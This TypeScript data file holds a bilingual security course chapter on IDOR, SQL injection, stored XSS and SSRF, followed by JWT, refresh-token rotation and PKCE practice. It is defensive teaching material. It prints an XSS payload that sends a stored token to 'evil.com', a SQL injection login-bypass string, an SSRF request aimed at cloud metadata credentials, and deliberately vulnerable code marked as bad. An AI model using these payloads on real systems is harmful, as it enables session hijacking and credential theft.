import type { Chapter } from '../types';

export const CHAPTER_07_SECURITY: Chapter = {
  id: 'security',
  num: '07',
  color: '#be123c',
  title: { vi: 'Bảo Mật Thực Chiến (OWASP, Auth & Tài Chính)', en: 'Production Security (OWASP, Auth & Fintech)' },
  lessons: [
    {
      id: 'owasp-idor-injection',
      chapterId: 'security',
      title: { vi: '4 Lỗ Hổng OWASP Phá Sập Công Ty: IDOR, SQLi, XSS & SSRF', en: '4 OWASP Holes That Sink Companies: IDOR, SQLi, XSS & SSRF' },
      subtitle: {
        vi: 'Từ lỗi sửa số trên URL xem trộm dữ liệu người khác (IDOR/BOLA #1 OWASP) tới SQLi, Stored XSS và SSRF trộm khóa Cloud.',
        en: 'From changing an ID in the URL to steal someone’s invoice (IDOR/BOLA) to SQLi, Stored XSS, and SSRF cloud key theft.',
      },
      duration: '10 min',
      level: 'Beginner',
      goals: [
        { vi: 'Phát hiện và bịt lỗ hổng #1 OWASP API: IDOR / BOLA (kiểm tra quyền sở hữu tại tầng DB)', en: 'Fix #1 OWASP API flaw: IDOR / BOLA with DB-scoped ownership checks' },
        { vi: 'Triệt tiêu SQL Injection bằng Parameterized Queries và Stored XSS bằng Escape + CSP', en: 'Eliminate SQL Injection via Parameterized Queries & XSS via Escape + CSP' },
        { vi: 'Chặn SSRF ngăn hacker dùng server nội bộ đọc AWS Metadata (`169.254.169.254`)', en: 'Block SSRF from probing internal cloud metadata (`169.254.169.254`)' },
      ],
      steps: [
        {
          shortLabel: { vi: 'IDOR / BOLA #1', en: 'IDOR / BOLA' },
          badge: { text: { vi: 'OWASP #1', en: 'OWASP #1' }, tone: 'problem' },
          title: { vi: 'Lỗ hổng dễ khai thác nhất thế giới: Đổi `/invoices/1042` thành `/invoices/1043`!', en: 'World’s Easiest Breach: Change `/invoices/1042` to `/invoices/1043`!' },
          analogy: {
            vi: 'Khách sạn chỉ kiểm tra bạn **có thẻ khách ở cổng** (Authentication), nhưng không kiểm tra thẻ của bạn có khớp **số phòng 1043** hay không (Authorization) — thế là bạn mở cửa sạch mọi phòng khác!',
            en: 'A hotel checks that you are a guest at the lobby (Authentication), but lets your keycard unlock **room 1043** belonging to someone else (broken Authorization)!',
          },
          paragraphs: [
            {
              vi: '**IDOR / BOLA (Broken Object Level Authorization)** đứng **TOP 1** danh sách OWASP API Security nhiều năm liền! Dev đã gắn middleware `requireAuth` nên tưởng an toàn, nhưng câu query chỉ lọc `WHERE id = req.params.id` mà **quên `AND user_id = req.user.id`** → Hacker viết vòng lặp `for (id = 1..500000)` hút sạch dữ liệu toàn công ty trong 3 phút!',
              en: '**IDOR/BOLA** is #1 on OWASP API Security! Middleware verified login, but the query only ran `WHERE id = $1` without `AND owner_id = $authUserId` — letting an attacker scrape every customer’s invoices in 3 minutes!',
            },
          ],
          codeCompare: {
            lang: 'ts',
            bad: `// ❌ Lỗ hổng IDOR kinh điển: Chỉ check đã đăng nhập, quên check quyền sở hữu!\napp.get('/api/invoices/:id', requireAuth, async (req, res) => {\n  const inv = await db.query('SELECT * FROM invoices WHERE id = $1', [req.params.id]);\n  res.json(inv); // Hacker xem trộm mọi hóa đơn!\n});`,
            good: `// ✅ Luôn ràng buộc tenant_id / user_id NGAY TRONG MỆNH ĐỀ WHERE!\napp.get('/api/invoices/:id', requireAuth, async (req, res) => {\n  const inv = await db.query(\n    'SELECT * FROM invoices WHERE id = $1 AND user_id = $2',\n    [req.params.id, req.user.id]\n  );\n  if (!inv) return res.status(404).json({ error: 'Not found' });\n  res.json(inv);\n});`,
          },
          metrics: [
            { label: { vi: 'Hóa đơn lộ lọt', en: 'Leaked Records' }, value: '500,000!', level: 'bad' },
            { label: { vi: 'Xếp hạng OWASP', en: 'OWASP Rank' }, value: '#1 API Risk', level: 'bad' },
          ],
          scene: {
            nodes: [
              { id: 'atk', kind: 'client', label: 'Attacker (User #7)', sublabel: 'GET /invoices/1043', gx: -2.2, gy: 0.6, state: 'hot' },
              { id: 'api', kind: 'app', label: 'Invoice API', sublabel: 'quên owner!', gx: 0, gy: 0.6, state: 'warn', pill: { text: 'IDOR BREACH!', tone: 'bad' } },
              { id: 'db', kind: 'db', label: 'Invoices DB', sublabel: 'trả của User #99!', gx: 2.3, gy: 0.6, state: 'hot' },
            ],
            edges: [
              { id: 'e1', from: 'atk', to: 'api', tone: 'bad', label: 'id=1043' },
              { id: 'e2', from: 'api', to: 'db', tone: 'bad', curve: -24, label: 'thiếu uid=7' },
            ],
            flows: [
              { edgeId: 'e1', kind: 'fail', count: 2 },
              { edgeId: 'e2', kind: 'fail', count: 2 },
            ],
          },
        },
        {
          shortLabel: { vi: 'SQL Injection', en: 'SQL Injection' },
          badge: { text: { vi: 'Lỗ hổng 2', en: 'Flaw 2' }, tone: 'problem' },
          title: { vi: 'SQL Injection: Nối chuỗi input biến dữ liệu thành câu lệnh phá hủy DB!', en: 'SQL Injection: String Concatenation Turns User Input Into Live SQL Commands!' },
          paragraphs: [
            {
              vi: 'Khi bạn ghép chuỗi `SELECT * FROM users WHERE email = "${email}"`, nếu hacker nhập `admin@co.com\' OR \'1\'=\'1\' --`, database hiểu nhầm **dữ liệu người dùng thành mã lệnh SQL** → đăng nhập thẳng tài khoản Admin hoặc đọc sạch bảng mật khẩu!',
              en: 'Interpolating user strings directly into SQL lets an attacker inject `\' OR \'1\'=\'1\' --`, turning untrusted data into executable database logic!',
            },
            {
              vi: '**Cách diệt 100%**: Luôn dùng **Parameterized Queries (Prepared Statements)** với placeholder `$1, $2` — trình điều khiển DB tách hoàn toàn mã lệnh SQL và dữ liệu ở tầng giao thức nhị phân!',
              en: '**100% Cure**: Always use **Parameterized Queries** (`$1, $2`) so the DB engine strictly separates SQL syntax from bound data values!',
            },
          ],
          codeCompare: {
            lang: 'ts',
            bad: `// ❌ Nối chuỗi trực tiếp -> Hacker chiếm quyền Admin trong 1 giây!\nconst sql = \`SELECT * FROM users WHERE email = '\${req.body.email}'\`;\nawait db.query(sql);`,
            good: `// ✅ Parameterized Query: DB chỉ xem $1 là dữ liệu thuần, KHÔNG bao giờ chạy!\nawait db.query('SELECT id, role FROM users WHERE email = $1', [req.body.email]);`,
          },
          metrics: [
            { label: { vi: 'Nối chuỗi', en: 'Concat SQL' }, value: 'Mất toàn bộ DB!', level: 'bad' },
            { label: { vi: 'Prepared Stmt', en: 'Parameterized' }, value: 'An toàn 100% ✓', level: 'good' },
          ],
          scene: {
            nodes: [
              { id: 'atk', kind: 'client', label: 'SQLi Payload', sublabel: "' OR 1=1 --", gx: -2.2, gy: 0.6, state: 'hot' },
              { id: 'api', kind: 'app', label: 'Prepared Stmt', sublabel: 'tách Code vs Data', gx: 0, gy: 0.6, state: 'ok', badge: 'PARAM $1' },
              { id: 'db', kind: 'db', label: 'Postgres DB', sublabel: 'vô hiệu hóa payload ✓', gx: 2.2, gy: 0.6, state: 'ok' },
            ],
            edges: [
              { id: 'e1', from: 'atk', to: 'api', tone: 'warn' },
              { id: 'e2', from: 'api', to: 'db', tone: 'good', label: 'bound literal' },
            ],
            flows: [{ edgeId: 'e2', kind: 'response', count: 1 }],
          },
        },
        {
          shortLabel: { vi: 'Stored XSS', en: 'Stored XSS' },
          badge: { text: { vi: 'Lỗ hổng 3', en: 'Flaw 3' }, tone: 'problem' },
          title: { vi: 'Stored XSS: 1 bình luận chứa `<img onerror=...>` trộm phiên của hàng nghìn khách!', en: 'Stored XSS: One Comment Containing `<img onerror=...>` Hijacks Thousands of Sessions!' },
          paragraphs: [
            {
              vi: 'Nếu web bạn gán bình luận khách hàng bằng `el.innerHTML = comment` (hoặc `dangerouslySetInnerHTML` không lọc), hacker đăng 1 bình luận chứa `<img src=x onerror="fetch(\'https://evil.com/?c=\'+localStorage.token)">`. Bất cứ ai (kể cả Admin!) mở trang đó lên đều **tự động chạy mã độc của hacker**!',
              en: 'Injecting untrusted strings into `innerHTML` executes attacker JavaScript inside every visitor’s (and Admin’s!) browser — stealing tokens and hijacking accounts!',
            },
            {
              vi: '**Phòng thủ 3 lớp**: (1) Luôn dùng `textContent` / auto-escaping của template; nếu bắt buộc render HTML/Markdown phải lọc qua **DOMPurify**. (2) Không lưu token trong `localStorage` (dùng `HttpOnly` Cookie). (3) Bật header **`Content-Security-Policy (CSP)`** cấm inline script!',
              en: '**3-Layer Defense**: (1) Prefer `textContent` (or sanitize HTML with DOMPurify). (2) Keep auth tokens in `HttpOnly` cookies. (3) Enforce strict **CSP** headers.',
            },
          ],
          metrics: [
            { label: { vi: 'innerHTML thô', en: 'Raw innerHTML' }, value: 'Trộm sạch phiên!', level: 'bad' },
            { label: { vi: 'textContent + CSP', en: 'Escaped + CSP' }, value: 'Chặn đứng ✓', level: 'good' },
          ],
          scene: {
            nodes: [
              { id: 'atk', kind: 'client', label: 'Comment Độc', sublabel: '<img onerror=...>', gx: -2.2, gy: 0.6, state: 'hot' },
              { id: 'api', kind: 'app', label: 'CSP + Escape', sublabel: 'textContent thuần', gx: 0, gy: 0.6, state: 'ok', badge: 'CSP GUARD' },
              { id: 'vic', kind: 'monitor', label: 'Trình duyệt Admin', sublabel: 'in chữ thường an toàn', gx: 2.2, gy: 0.6, state: 'ok' },
            ],
            edges: [
              { id: 'e1', from: 'atk', to: 'api', tone: 'warn' },
              { id: 'e2', from: 'api', to: 'vic', tone: 'good', label: 'escaped text' },
            ],
            flows: [{ edgeId: 'e2', kind: 'response', count: 1 }],
          },
        },
        {
          shortLabel: { vi: 'SSRF Cloud Key!', en: 'SSRF Attack!' },
          badge: { text: { vi: 'Lỗ hổng 4', en: 'Flaw 4' }, tone: 'problem' },
          title: { vi: 'SSRF: Tính năng "Tải ảnh đại diện từ URL" bị lợi dụng trộm sạch AWS IAM Key!', en: 'SSRF: "Import Avatar from URL" Weaponized to Steal AWS Cloud Credentials!' },
          analogy: {
            vi: 'Nhờ anh bảo vệ bên trong công ty (Backend Server) đi lấy hộ 1 tờ giấy — nhưng bạn đưa cho anh ta địa chỉ **két sắt nội bộ trong phòng giám đốc** mà người ngoài không bao giờ vào được!',
            en: 'Asking an inside employee (your Backend Server) to fetch a URL for you — and handing them the address of the **internal cloud vault** that outsiders can’t reach!',
          },
          paragraphs: [
            {
              vi: 'Server bạn có tính năng nhận URL từ user (`POST /fetch-preview { url }`) rồi chạy `fetch(url)`. Hacker gửi `url: "http://169.254.169.254/latest/meta-data/iam/security-credentials/"` (hoặc `http://127.0.0.1:6379` Redis nội bộ). Server thật thà gọi vào mạng nội bộ và trả thẳng **AWS Secret Key** về cho hacker!',
              en: 'If your backend fetches user-supplied URLs blindly, an attacker passes `http://169.254.169.254/latest/meta-data/` or internal Redis IPs — reading cloud IAM keys directly from inside your VPC!',
            },
            {
              vi: '**Chặn đứng SSRF**: Giải DNS trước rồi **cấm tuyệt đối mọi IP private/loopback/link-local** (`127.0.0.0/8`, `10.0.0.0/8`, `169.254.169.254`, `::1`), chặn HTTP redirect sang IP nội bộ, và bật bắt buộc **AWS IMDSv2**!',
              en: '**Block SSRF**: Resolve DNS and **deny all private/loopback/link-local IP ranges** (`127.x`, `10.x`, `169.254.x`), disable blind redirects, and enforce **AWS IMDSv2**!',
            },
          ],
          metrics: [
            { label: { vi: 'Fetch URL mù quáng', en: 'Blind Fetch' }, value: 'Lộ AWS IAM Key!', level: 'bad' },
            { label: { vi: 'Egress IP Filter', en: 'IP Allowlist' }, value: 'Chặn IP nội bộ ✓', level: 'good' },
          ],
          scene: {
            nodes: [
              { id: 'atk', kind: 'client', label: 'Attacker', sublabel: '169.254.169.254', gx: -2.3, gy: 0.6, state: 'hot' },
              { id: 'api', kind: 'gateway', label: 'SSRF Proxy Guard', sublabel: 'cấm private CIDR!', gx: -0.1, gy: 0.6, state: 'ok', badge: 'DENY 169.254' },
              { id: 'meta', kind: 'cloud', label: 'AWS Metadata', sublabel: 'IMDSv2 (An toàn)', gx: 2.2, gy: 0.6, state: 'ok' },
            ],
            edges: [
              { id: 'e1', from: 'atk', to: 'api', tone: 'bad', label: 'URL nội bộ' },
              { id: 'e2', from: 'api', to: 'meta', tone: 'dim', dashed: true, label: 'BỊ CHẶN ✕' },
            ],
            flows: [{ edgeId: 'e1', kind: 'fail', count: 2 }],
          },
        },
        {
          shortLabel: { vi: 'Phòng Thủ Sâu', en: 'Defense Depth' },
          badge: { text: { vi: 'Tổng hợp', en: 'Fix' }, tone: 'fix' },
          title: { vi: 'Defense-in-Depth: Không bao giờ tin 1 lớp bảo vệ duy nhất!', en: 'Defense-in-Depth: Never Rely on One Single Security Layer!' },
          paragraphs: [
            {
              vi: 'Hệ thống thật luôn xếp chồng nhiều lớp giáp độc lập:\n1. **Edge**: WAF + Rate Limit + TLS 1.3.\n2. **API**: Validate đầu vào bằng Schema (Zod/Pydantic) + Phân quyền chặt theo `owner_id` (và Postgres **Row-Level Security — RLS**).\n3. **Data**: Parameterized SQL + Mã hóa bí mật bằng KMS + Nguyên tắc **Đặc quyền tối thiểu (Least Privilege)**.',
              en: 'Stack independent shields: Edge WAF/Rate-Limit → Strict Schema Validation + Object Ownership Checks (plus Postgres **RLS**) → Parameterized SQL & Least-Privilege IAM.',
            },
          ],
          metrics: [
            { label: { vi: 'Lớp bảo vệ', en: 'Defense Layers' }, value: '4 tầng độc lập', level: 'good' },
          ],
          scene: {
            nodes: [
              { id: 'w', kind: 'gateway', label: '1. WAF + AuthZ', sublabel: 'owner_id check', gx: -2.2, gy: 0.6, state: 'ok' },
              { id: 's', kind: 'app', label: '2. Zod + CSP', sublabel: 'sanitize + egress', gx: 0, gy: 0.6, state: 'ok' },
              { id: 'd', kind: 'db', label: '3. Param + RLS', sublabel: 'tầng dữ liệu', gx: 2.2, gy: 0.6, state: 'ok', badge: 'HARDENED' },
            ],
            edges: [
              { id: 'e1', from: 'w', to: 's', tone: 'good' },
              { id: 'e2', from: 's', to: 'd', tone: 'good' },
            ],
            flows: [{ edgeId: 'e2', kind: 'response', count: 2 }],
          },
        },
        {
          shortLabel: { vi: 'Tổng Kết', en: 'Recap' },
          badge: { text: { vi: 'Tư duy cốt lõi', en: 'Recap' }, tone: 'recap' },
          title: { vi: '4 câu hỏi bảo mật bắt buộc trong mọi buổi Code Review', en: '4 Security Questions for Every Pull Request Review' },
          paragraphs: [
            {
              vi: '1. **IDOR**: Query có kèm `AND user_id / tenant_id = currentUser` chưa?\n2. **SQLi**: Có chỗ nào nối chuỗi động vào SQL/Shell không?\n3. **XSS**: Có chỗ nào dùng `innerHTML` / `v-html` với dữ liệu user không?\n4. **SSRF**: Server có tự gọi HTTP tới URL do user truyền vào không?',
              en: '1. **IDOR**: Is every object query scoped to `owner_id`/`tenant_id`?\n2. **SQLi**: Are all queries strictly parameterized?\n3. **XSS**: Any raw `innerHTML` with user input?\n4. **SSRF**: Are user-provided URLs blocked from private IPs?',
            },
          ],
          metrics: [
            { label: { vi: 'Rủi ro OWASP Top 4', en: 'Top 4 Risks' }, value: 'Đã chặn sạch ✓', level: 'good' },
          ],
          scene: {
            nodes: [
              { id: 'a', kind: 'app', label: 'PR Security Gate', sublabel: 'IDOR·SQLi·XSS·SSRF', gx: -1.8, gy: 0.6, state: 'ok' },
              { id: 'b', kind: 'db', label: 'Production Vault', sublabel: 'An toàn tuyệt đối', gx: 1.6, gy: 0.6, state: 'ok' },
            ],
            edges: [{ id: 'e1', from: 'a', to: 'b', tone: 'good' }],
            flows: [{ edgeId: 'e1', kind: 'response', count: 2 }],
          },
        },
      ],
    },

    // =========================================================================
    // LESSON 2: AUTHENTICATION, JWT & REFRESH TOKEN ROTATION
    // =========================================================================
    {
      id: 'jwt-refresh-rotation',
      chapterId: 'security',
      title: { vi: 'Authentication, JWT, HttpOnly Cookie & Refresh Token Rotation', en: 'Auth, JWT, HttpOnly Cookies & Refresh Token Rotation' },
      subtitle: {
        vi: 'Giải mã sự thật về JWT (chỉ ký, KHÔNG mã hóa!), vì sao `localStorage` nguy hiểm, và cơ chế phát hiện trộm Token trong 1 giây.',
        en: 'Demystify JWTs (signed, NOT encrypted!), why `localStorage` leaks tokens, and Refresh Token Reuse Detection.',
      },
      duration: '10 min',
      level: 'Intermediate',
      goals: [
        { vi: 'Hiểu bản chất 3 phần của JWT và sự khác biệt giữa Session vs Stateless JWT', en: 'Understand JWT structure and Stateful Sessions vs Stateless JWTs' },
        { vi: 'Biết tại sao phải cất Refresh Token vào `HttpOnly; Secure; SameSite` Cookie', en: 'Store Refresh Tokens safely in `HttpOnly; Secure; SameSite` Cookies' },
        { vi: 'Thiết kế Access 10 phút + Refresh Token Rotation & Reuse Detection tự khóa hacker', en: 'Design 10-min Access Tokens + Refresh Rotation with Reuse Detection' },
      ],
      steps: [
        {
          shortLabel: { vi: 'Bản Chất JWT', en: 'JWT Anatomy' },
          badge: { text: { vi: 'Cơ bản', en: 'Idea' }, tone: 'idea' },
          title: { vi: 'Sự thật nhiều người hiểu nhầm: JWT KHÔNG hề mã hóa dữ liệu!', en: 'Big Misconception: JWTs Are Signed, NOT Encrypted!' },
          analogy: {
            vi: 'JWT giống **tấm thẻ nhân viên in chữ công khai và ép nhựa có con dấu chống giả của công ty (Signature)**: bất kỳ ai nhặt được cũng **đọc sạch chữ trên thẻ** (`Base64 decode`), nhưng không ai sửa được `role: "user"` thành `"admin"` vì làm hỏng con dấu chữ ký!',
            en: 'A JWT is a **transparent laminated badge with a tamper-proof seal (Signature)**: anyone can read the claims (`Base64 decode`), they just cannot alter `role: "user"` to `"admin"` without breaking the signature!',
          },
          paragraphs: [
            {
              vi: 'Vì Payload chỉ mã hóa Base64Url công khai, **tuyệt đối không nhét mật khẩu, số CCCD, hay API key bí mật vào JWT**! Ưu điểm của JWT là xác thực ngay tại Gateway (0 ms, không cần hỏi DB), nhưng nhược điểm chí mạng là **không thể thu hồi (Revoke) ngay lập tức** khi user bấm "Đăng xuất" hoặc bị hack!',
              en: 'Never put passwords or PII in a JWT! Its superpower is zero-DB verification at the Gateway — its Achilles’ heel is that you **cannot instantly revoke** a long-lived stateless JWT!',
            },
          ],
          metrics: [
            { label: { vi: 'Payload JWT', en: 'JWT Payload' }, value: 'Công khai (Base64!)', level: 'warn' },
            { label: { vi: 'Chống sửa đổi', en: 'Integrity' }, value: 'RS256 / EdDSA ✓', level: 'good' },
          ],
          scene: {
            nodes: [
              { id: 'c', kind: 'client', label: 'Client Browser', sublabel: 'giữ JWT Badge', gx: -2.2, gy: 0.6, state: 'active' },
              { id: 'gw', kind: 'gateway', label: 'API Gateway', sublabel: 'verify Signature (0ms)', gx: 0.1, gy: 0.6, state: 'ok', badge: 'STATELESS' },
              { id: 'api', kind: 'app', label: 'Backend API', sublabel: 'tin user_id từ GW', gx: 2.2, gy: 0.6, state: 'ok' },
            ],
            edges: [
              { id: 'e1', from: 'c', to: 'gw', tone: 'good', label: 'Header.Payload.Sig' },
              { id: 'e2', from: 'gw', to: 'api', tone: 'good' },
            ],
            flows: [{ edgeId: 'e1', kind: 'request', count: 2 }],
          },
        },
        {
          shortLabel: { vi: 'Bẫy localStorage', en: 'Storage Trap' },
          badge: { text: { vi: 'Cạm bẫy', en: 'Problem' }, tone: 'problem' },
          title: { vi: 'Cất JWT sống 30 ngày trong `localStorage`: 1 lỗ hổng XSS là mất tài khoản cả tháng!', en: '30-Day JWT in `localStorage`: One XSS Script = 30 Days of Unstoppable Hijack!' },
          paragraphs: [
            {
              vi: 'Mọi script JS chạy trên trang (kể cả 1 thư viện npm bên thứ 3 bị nhiễm mã độc) đều đọc được `localStorage.getItem("token")`! Nếu JWT đó sống tới 30 ngày và không lưu trạng thái trên server, **dù nạn nhân đổi mật khẩu hay bấm Đăng xuất, hacker vẫn dùng JWT đánh cắp đó hút dữ liệu suốt 30 ngày!**',
              en: 'Any XSS or compromised 3rd-party JS script can steal `localStorage`! And if that JWT lives for 30 days statelessly, **not even clicking Logout or changing passwords can stop the attacker**!',
            },
          ],
          metrics: [
            { label: { vi: 'JS đọc được?', en: 'JS Readable?' }, value: 'CÓ! (Nguy hiểm)', level: 'bad' },
            { label: { vi: 'Khả năng thu hồi', en: 'Revocable?' }, value: 'Không thể!', level: 'bad' },
          ],
          scene: {
            nodes: [
              { id: 'xss', kind: 'client', label: 'Script XSS', sublabel: 'localStorage.getItem', gx: -2.2, gy: 0.6, state: 'hot', pill: { text: 'TRỘM TOKEN 30 NGÀY!', tone: 'bad' } },
              { id: 'gw', kind: 'gateway', label: 'API Gateway', sublabel: 'không biết bị trộm!', gx: 0.1, gy: 0.6, state: 'warn' },
              { id: 'api', kind: 'app', label: 'Victim Account', sublabel: 'bị chiếm 30 ngày!', gx: 2.2, gy: 0.6, state: 'hot' },
            ],
            edges: [
              { id: 'e1', from: 'xss', to: 'gw', tone: 'bad', label: 'stolen JWT' },
              { id: 'e2', from: 'gw', to: 'api', tone: 'bad' },
            ],
            flows: [{ edgeId: 'e1', kind: 'fail', count: 3 }],
          },
        },
        {
          shortLabel: { vi: 'Cặp Token Chuẩn', en: 'Dual Tokens' },
          badge: { text: { vi: 'Kiến trúc chuẩn', en: 'Technique' }, tone: 'technique' },
          title: { vi: 'Tách đôi: Access Token sống 10 phút (RAM) + Refresh Token trong `HttpOnly` Cookie!', en: 'Split Pair: 10-Min Access Token (Memory) + `HttpOnly` Cookie Refresh Token!' },
          paragraphs: [
            {
              vi: '• **Access Token (JWT)**: Sống cực ngắn (**10–15 phút**), giữ trong biến RAM (không lưu `localStorage`), dùng gọi mọi API tốc độ cao.\n• **Refresh Token (Opaque random string)**: Sống 14 ngày, lưu hash trong DB và gửi cho trình duyệt qua **Cookie `HttpOnly; Secure; SameSite=Lax; Path=/auth/refresh`** → Mã JS độc hại **không thể nào đọc thấy** bằng `document.cookie`!',
              en: '• **Access Token**: Short-lived (**10 min**) kept only in JS memory.\n• **Refresh Token**: Saved hashed in DB, delivered in an **`HttpOnly; Secure; SameSite=Lax`** cookie — completely invisible to XSS JavaScript!',
            },
          ],
          codeCompare: {
            lang: 'http',
            bad: `# ❌ Trả JWT 30 ngày trong JSON để FE lưu localStorage (dính XSS chết ngay!)\nHTTP/1.1 200 OK\n{ "token": "eyJhbG...30_days_valid" }`,
            good: `# ✅ Refresh Token khóa chặt trong HttpOnly Cookie + Access JWT chỉ 10 phút!\nSet-Cookie: rt=opaque_hash_v1; HttpOnly; Secure; SameSite=Lax; Path=/api/auth/refresh; Max-Age=1209600\n{ "accessToken": "eyJhbG...10_min_only" }`,
          },
          metrics: [
            { label: { vi: 'Access TTL', en: 'Access TTL' }, value: '10 phút', level: 'good' },
            { label: { vi: 'XSS trộm Refresh?', en: 'XSS Steals RT?' }, value: 'Bất khả thi (HttpOnly)', level: 'good' },
          ],
          scene: {
            nodes: [
              { id: 'c', kind: 'client', label: 'Browser', sublabel: 'Access (10m) + HttpOnly RT', gx: -2.2, gy: 0.6, state: 'ok' },
              { id: 'auth', kind: 'gateway', label: 'Auth Server', sublabel: 'kiểm DB khi refresh', gx: 0.1, gy: 0.6, state: 'active', badge: 'HTTPONLY' },
              { id: 'db', kind: 'db', label: 'Session Store', sublabel: 'thu hồi ngay tức thì', gx: 2.2, gy: 0.6, state: 'ok' },
            ],
            edges: [
              { id: 'e1', from: 'c', to: 'auth', tone: 'good', label: 'Cookie tự đính kèm' },
              { id: 'e2', from: 'auth', to: 'db', tone: 'good' },
            ],
            flows: [{ edgeId: 'e1', kind: 'response', count: 2 }],
          },
        },
        {
          shortLabel: { vi: 'Token Rotation!', en: 'Reuse Detect!' },
          badge: { text: { vi: 'Bẫy bắt trộm', en: 'Fix' }, tone: 'fix' },
          title: { vi: 'Refresh Token Rotation & Reuse Detection: Bắt sống hacker ngay khi vừa dùng trộm!', en: 'Refresh Token Rotation & Reuse Detection: Catching Token Thieves Instantly!' },
          analogy: {
            vi: 'Mỗi lần bạn đổi vé mới (`RT_1 → RT_2`), vé cũ `RT_1` bị **xé bỏ và ghi vào sổ đen**. Nếu 5 phút sau có ai mang bản sao của `RT_1` tới quầy đòi đổi vé, bảo vệ biết chắc **có kẻ trộm bản sao** → **lập tức vô hiệu hóa toàn bộ chùm vé (`family_id`)** buộc đăng nhập lại!',
            en: 'Every refresh rotates `RT_1 → RT_2` and marks `RT_1` as **used**. If anyone ever replays the already-used `RT_1`, the server knows theft occurred and **revokes the entire token family immediately**!',
          },
          paragraphs: [
            {
              vi: 'Cơ chế này (chuẩn Auth0 / Okta / OAuth 2.1) giải quyết triệt để rủi ro ngay cả khi thiết bị bị đánh cắp cookie vật lý: chỉ cần 1 trong 2 bên (nạn nhân hoặc hacker) gọi `/refresh` trước, người đến sau dùng lại `RT_1` cũ sẽ **kích hoạt báo động đỏ khóa sạch toàn bộ phiên trong 1 mili-giây**!',
              en: 'Whichever party refreshes second replays the spent `RT_1`, immediately triggering a **Reuse Detection alarm** that kills both sessions and alerts the user!',
            },
          ],
          changes: [
            { kind: 'add', text: { vi: 'Mỗi lần `/refresh` phát `RT_n+1` mới và đánh dấu `RT_n` là `USED`', en: 'Rotate `RT_n → RT_n+1` on every refresh and mark `RT_n` as `USED`' } },
            { kind: 'warn', text: { vi: 'Phát hiện gọi lại `RT` đã `USED` → `REVOKE` toàn bộ `family_id`!', en: 'Replaying any `USED` RT → immediately revoke entire `family_id`!' } },
          ],
          metrics: [
            { label: { vi: 'Phát hiện trộm', en: 'Theft Detection' }, value: 'Tự động 100% ✓', level: 'good' },
            { label: { vi: 'Hành động', en: 'Action' }, value: 'Revoke Family', level: 'good' },
          ],
          scene: {
            nodes: [
              { id: 'atk', kind: 'client', label: 'Hacker dùng lại RT_1', sublabel: 'status: ALREADY USED!', gx: -2.2, gy: -0.6, state: 'hot', pill: { text: 'REUSE DETECTED!', tone: 'bad' } },
              { id: 'usr', kind: 'client', label: 'User thật (RT_2)', sublabel: 'buộc login lại an toàn', gx: -2.2, gy: 1.4, state: 'warn' },
              { id: 'auth', kind: 'gateway', label: 'Auth Guard', sublabel: 'REVOKE family_42!', gx: 0.4, gy: 0.4, state: 'active', badge: 'LOCKDOWN' },
              { id: 'db', kind: 'db', label: 'Token Family', sublabel: 'RT_1 & RT_2: REVOKED', gx: 2.3, gy: 0.4, state: 'ok' },
            ],
            edges: [
              { id: 'e1', from: 'atk', to: 'auth', tone: 'bad', label: 'replay RT_1!' },
              { id: 'e2', from: 'auth', to: 'db', tone: 'good', label: 'khóa cả chùm!' },
            ],
            flows: [{ edgeId: 'e1', kind: 'fail', count: 2 }],
          },
        },
        {
          shortLabel: { vi: 'OAuth2 + PKCE', en: 'OAuth2 PKCE' },
          badge: { text: { vi: 'Mở rộng', en: 'Idea' }, tone: 'idea' },
          title: { vi: 'Đăng nhập Google/GitHub (OAuth2): Tại sao Mobile & SPA bắt buộc dùng PKCE?', en: 'Login with Google/GitHub (OAuth2): Why Mobile & SPAs Require PKCE!' },
          paragraphs: [
            {
              vi: 'Ứng dụng SPA/Mobile không thể giấu `client_secret` (ai cũng dịch ngược app đọc được). **PKCE (Proof Key for Code Exchange)** thay thế `client_secret` bằng mật khẩu dùng 1 lần động: App tạo ngẫu nhiên `code_verifier`, gửi bản băm `SHA256(verifier)` lúc mở trang Google, rồi gửi `code_verifier` gốc khi đổi lấy token → **Chặn sạch tấn công chặn bắt Authorization Code**!',
              en: 'SPAs and mobile apps cannot hide a static `client_secret`. **PKCE** uses a dynamic one-time `code_verifier` + `SHA256` challenge so an intercepted Authorization Code is completely useless to an attacker!',
            },
          ],
          metrics: [
            { label: { vi: 'Chuẩn OAuth 2.1', en: 'OAuth 2.1' }, value: 'Auth Code + PKCE', level: 'good' },
          ],
          scene: {
            nodes: [
              { id: 'c', kind: 'client', label: 'SPA / Mobile', sublabel: 'verifier + SHA256', gx: -2, gy: 0.6, state: 'ok' },
              { id: 'idp', kind: 'cloud', label: 'Google / OIDC', sublabel: 'khớp SHA256 ✓', gx: 1.6, gy: 0.6, state: 'ok', badge: 'PKCE' },
            ],
            edges: [{ id: 'e1', from: 'c', to: 'idp', tone: 'good', bidirectional: true, label: 'chống trộm code' }],
            flows: [{ edgeId: 'e1', kind: 'response', count: 2 }],
          },
        },
        {
          shortLabel: { vi: 'Tổng Kết', en: 'Recap' },
          badge: { text: { vi: 'Tư duy cốt lõi', en: 'Recap' }, tone: 'recap' },
          title: { vi: 'Đừng bao giờ tự chế thuật toán Crypto/Auth: 4 nguyên tắc vàng', en: '4 Golden Rules of Production Authentication' },
          paragraphs: [
            {
              vi: '1. Hash mật khẩu bằng **Argon2id** (hoặc bcrypt cost ≥ 12) — không bao giờ dùng MD5/SHA256 trần!\n2. Access Token ngắn (10m) + Refresh Token trong **`HttpOnly; Secure; SameSite=Lax`** Cookie.\n3. Bật **Refresh Token Rotation + Reuse Detection**.\n4. App web truyền thống (Monolith/BFF) hoàn toàn nên dùng **Stateful Redis Session Cookie** — đơn giản, thu hồi 0 ms và siêu an toàn!',
              en: '1. Hash passwords with **Argon2id** (never raw SHA256).\n2. Short Access JWT + **`HttpOnly` Cookie** Refresh Token.\n3. Enable **Rotation + Reuse Detection**.\n4. For BFF/Monoliths, classic **Redis Session Cookies** are simpler and instantly revocable!',
            },
          ],
          metrics: [
            { label: { vi: 'Password Hash', en: 'Password Hash' }, value: 'Argon2id', level: 'good' },
            { label: { vi: 'Auth chuẩn', en: 'Auth Pattern' }, value: 'HttpOnly + Rotate', level: 'good' },
          ],
          scene: {
            nodes: [
              { id: 'a', kind: 'client', label: 'HttpOnly Cookie', sublabel: 'chống XSS/CSRF', gx: -1.8, gy: 0.6, state: 'ok' },
              { id: 'b', kind: 'gateway', label: 'Rotation + Argon2id', sublabel: 'Zero-trust Auth', gx: 1.6, gy: 0.6, state: 'ok' },
            ],
            edges: [{ id: 'e1', from: 'a', to: 'b', tone: 'good' }],
